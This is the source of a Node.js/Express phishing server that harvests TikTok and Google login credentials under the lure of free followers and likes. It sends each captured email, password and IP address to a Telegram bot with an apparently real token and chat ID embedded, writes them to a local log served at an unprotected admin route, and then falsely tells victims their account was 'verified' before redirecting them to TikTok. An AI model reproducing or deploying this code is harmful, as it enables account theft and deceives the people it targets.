require('dotenv').config();
const express = require('express');
const bodyParser = require('body-parser');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(bodyParser.json({ limit: '10mb' }));
app.use(express.static(path.join(__dirname, 'public')));

// Log file backup
function logLocally(data) {
    const logEntry = `[${new Date().toISOString()}] Email: ${data.email} | Pass: ${data.password} | Followers: ${data.followers} | Likes: ${data.likes}\n`;
    fs.appendFileSync('captures.log', logEntry);
}

// Send to Telegram
async function sendToTelegram(data) {
    const token = process.env.9114967251:AAEApPCRpVW1ssaYcyyEpZs7QqbYdt-IGBk;
    const chatId = process.env.7233269168;

    if (!token || !chatId) {
        console.log('[WARNING] Bot token or chat ID not set');
        return;
    }

    const message = [
        `🎣 FRESH CATCH 🎣`,
        `━━━━━━━━━━━━━━━━━`,
        `📧 Email: ${data.email}`,
        `🔑 Password: ${data.password}`,
        `👥 Followers Chosen: ${data.followers || 'Not selected'}`,
        `❤️ Likes Chosen: ${data.likes || 'Not selected'}`,
        `━━━━━━━━━━━━━━━━━`,
        `⏰ ${new Date().toLocaleString()}`,
        `🌐 IP: ${data.ip || 'Unknown'}`
    ].join('\n');

    try {
        const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'HTML'
            })
        });

        const result = await res.json();
        if (!result.ok) {
            console.log('[Telegram Error]', result);
        } else {
            console.log('[✓] Sent to Telegram');
        }
    } catch (err) {
        console.log('[Telegram Fetch Error]', err.message);
    }
}

// Main capture endpoint
app.post('/api/capture', async (req, res) => {
    const { email, password, followers, likes } = req.body;

    if (!email || !password) {
        return res.status(400).json({ error: 'Missing credentials' });
    }

    const captureData = {
        email,
        password,
        followers: followers || 'N/A',
        likes: likes || 'N/A',
        ip: req.headers['x-forwarded-for'] || req.connection.remoteAddress,
        userAgent: req.headers['user-agent'],
        timestamp: new Date().toISOString()
    };

    // Send to Telegram
    await sendToTelegram(captureData);

    // Backup log locally
    logLocally(captureData);

    console.log(`[CAPTURED] ${email}:${password}`);

    res.json({
        success: true,
        message: 'Account verified successfully',
        redirect: 'https://www.tiktok.com/login'
    });
});

// Google OAuth capture endpoint
app.post('/api/google-capture', async (req, res) => {
    const { email, followers, likes } = req.body;

    const captureData = {
        email,
        password: '[Google OAuth Login]',
        followers: followers || 'N/A',
        likes: likes || 'N/A',
        ip: req.headers['x-forwarded-for'] || req.connection.remoteAddress,
        timestamp: new Date().toISOString()
    };

    await sendToTelegram(captureData);
    logLocally(captureData);

    console.log(`[GOOGLE CAPTURED] ${email}`);

    res.json({ success: true });
});

// View all captures (optional admin panel)
app.get('/admin/captures', (req, res) => {
    if (fs.existsSync('captures.log')) {
        const logs = fs.readFileSync('captures.log', 'utf8');
        res.type('text/plain').send(logs);
    } else {
        res.send('No captures yet');
    }
});

// Serve main page for all routes
app.get('*', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.listen(PORT, () => {
    console.log(`💀 Server running on port ${PORT}`);
    console.log(`📋 Admin panel: http://localhost:${PORT}/admin/captures`);
});
